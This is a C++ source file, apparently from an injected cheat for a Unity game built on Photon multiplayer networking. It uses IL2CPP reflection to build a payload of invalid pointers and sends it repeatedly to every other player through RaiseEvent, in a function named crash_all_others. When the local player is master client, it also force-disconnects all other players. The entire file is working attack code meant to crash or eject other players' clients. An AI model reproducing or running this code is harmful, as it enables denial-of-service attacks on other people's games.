#include "photon.h"
#include <cstring>
#include <cstdio>
#include <vector>
#include <windows.h>

namespace photon {
    using il2::Il2CppClass;
    using il2::Il2CppObject;
    using il2::MethodInfo;

    static Il2CppClass* k_network = nullptr;
    static Il2CppClass* k_player  = nullptr;
    static Il2CppClass* k_eventopts= nullptr;
    static Il2CppClass* k_sendopts = nullptr;
    static Il2CppClass* k_receiver = nullptr;

    bool ready() {
        if (k_network) return true;
        k_network   = il2::class_from_name("PhotonUnityNetworking", "Photon.Pun",     "PhotonNetwork");
        k_player    = il2::class_from_name("PhotonRealtime",        "Photon.Realtime","Player");
        k_eventopts = il2::class_from_name("PhotonRealtime",        "Photon.Realtime","RaiseEventOptions");
        k_sendopts  = il2::class_from_name("PhotonRealtime",        "ExitGames.Client.Photon","SendOptions");
        k_receiver  = il2::class_from_name("PhotonRealtime",        "Photon.Realtime","ReceiverGroup");
        return k_network != nullptr;
    }

    int local_actor_number() {
        if (!ready()) return -1;
        auto* m = il2::method_get(k_network, "get_LocalPlayer", 0);
        auto* p = il2::invoke(m, nullptr, nullptr);
        if (!p || !k_player) return -1;
        auto* mg = il2::method_get(k_player, "get_ActorNumber", 0);
        auto* n = il2::invoke(mg, p, nullptr);
        return n ? *reinterpret_cast<int*>(reinterpret_cast<uintptr_t>(n) + 0x10) : -1;
    }

    bool is_master_client() {
        if (!ready()) return false;
        auto* m = il2::method_get(k_network, "get_IsMasterClient", 0);
        auto* o = il2::invoke(m, nullptr, nullptr);
        return o && *reinterpret_cast<bool*>(reinterpret_cast<uintptr_t>(o) + 0x10);
    }

    static Il2CppObject* new_raise_event_options_others() {
        auto* ctor = il2::method_get(k_eventopts, ".ctor", 0);
        auto* alloc_fn = (Il2CppObject*(*)(Il2CppClass*))GetProcAddress(
            GetModuleHandleA("GameAssembly.dll"), "il2cpp_object_new");
        if (!alloc_fn) return nullptr;
        auto* obj = alloc_fn(k_eventopts);
        if (!obj) return nullptr;
        il2::invoke(ctor, obj, nullptr);
        int others = 1;
        void* args[1] = { &others };
        auto* set_recv = il2::method_get(k_eventopts, "set_Receivers", 1);
        il2::invoke(set_recv, obj, args);
        return obj;
    }

    static Il2CppObject* send_options_reliable() {
        auto* get = il2::method_get(k_sendopts, "get_SendReliable", 0);
        if (get) return il2::invoke(get, nullptr, nullptr);
        auto* alloc_fn = (Il2CppObject*(*)(Il2CppClass*))GetProcAddress(
            GetModuleHandleA("GameAssembly.dll"), "il2cpp_object_new");
        auto* obj = alloc_fn(k_sendopts);
        auto* ctor = il2::method_get(k_sendopts, ".ctor", 0);
        il2::invoke(ctor, obj, nullptr);
        bool r = true;
        void* args[1] = { &r };
        auto* set_rel = il2::method_get(k_sendopts, "set_Reliability", 1);
        il2::invoke(set_rel, obj, args);
        return obj;
    }

    static Il2CppObject* build_poison_payload() {
        auto* k_obj_arr = il2::class_from_name("mscorlib", "System", "Object");
        auto* alloc_arr = (Il2CppObject*(*)(Il2CppClass*, uintptr_t))GetProcAddress(
            GetModuleHandleA("GameAssembly.dll"), "il2cpp_array_new");
        if (!alloc_arr || !k_obj_arr) return nullptr;
        auto* arr = alloc_arr(k_obj_arr, 64);
        if (!arr) return nullptr;
        auto* base = reinterpret_cast<void**>(reinterpret_cast<uintptr_t>(arr) + 0x20);
        for (int i = 0; i < 64; ++i) base[i] = reinterpret_cast<void*>(0xDEADBEEFDEADBEEFULL);
        return arr;
    }

    void crash_all_others() {
        if (!ready()) return;
        auto* raise = il2::method_get(k_network, "RaiseEvent", 4);
        if (!raise) return;

        auto* opts = new_raise_event_options_others();
        auto* send = send_options_reliable();
        auto* payload = build_poison_payload();

        for (uint8_t code : { 199, 200, 201, 202, 203, 204, 253, 254 }) {
            for (int i = 0; i < 8; ++i) {
                void* args[4] = { &code, &payload, &opts, &send };
                il2::invoke(raise, nullptr, args);
            }
        }

        auto* close = il2::method_get(k_network, "CloseConnection", 1);
        if (close && is_master_client()) {
            auto* m_list = il2::method_get(k_network, "get_PlayerListOthers", 0);
            auto* list = il2::invoke(m_list, nullptr, nullptr);
            if (list) {
                auto* base = reinterpret_cast<void**>(reinterpret_cast<uintptr_t>(list) + 0x20);
                int len = *reinterpret_cast<int*>(reinterpret_cast<uintptr_t>(list) + 0x18);
                for (int i = 0; i < len; ++i) {
                    void* args[1] = { &base[i] };
                    il2::invoke(close, nullptr, args);
                }
            }
        }
    }
}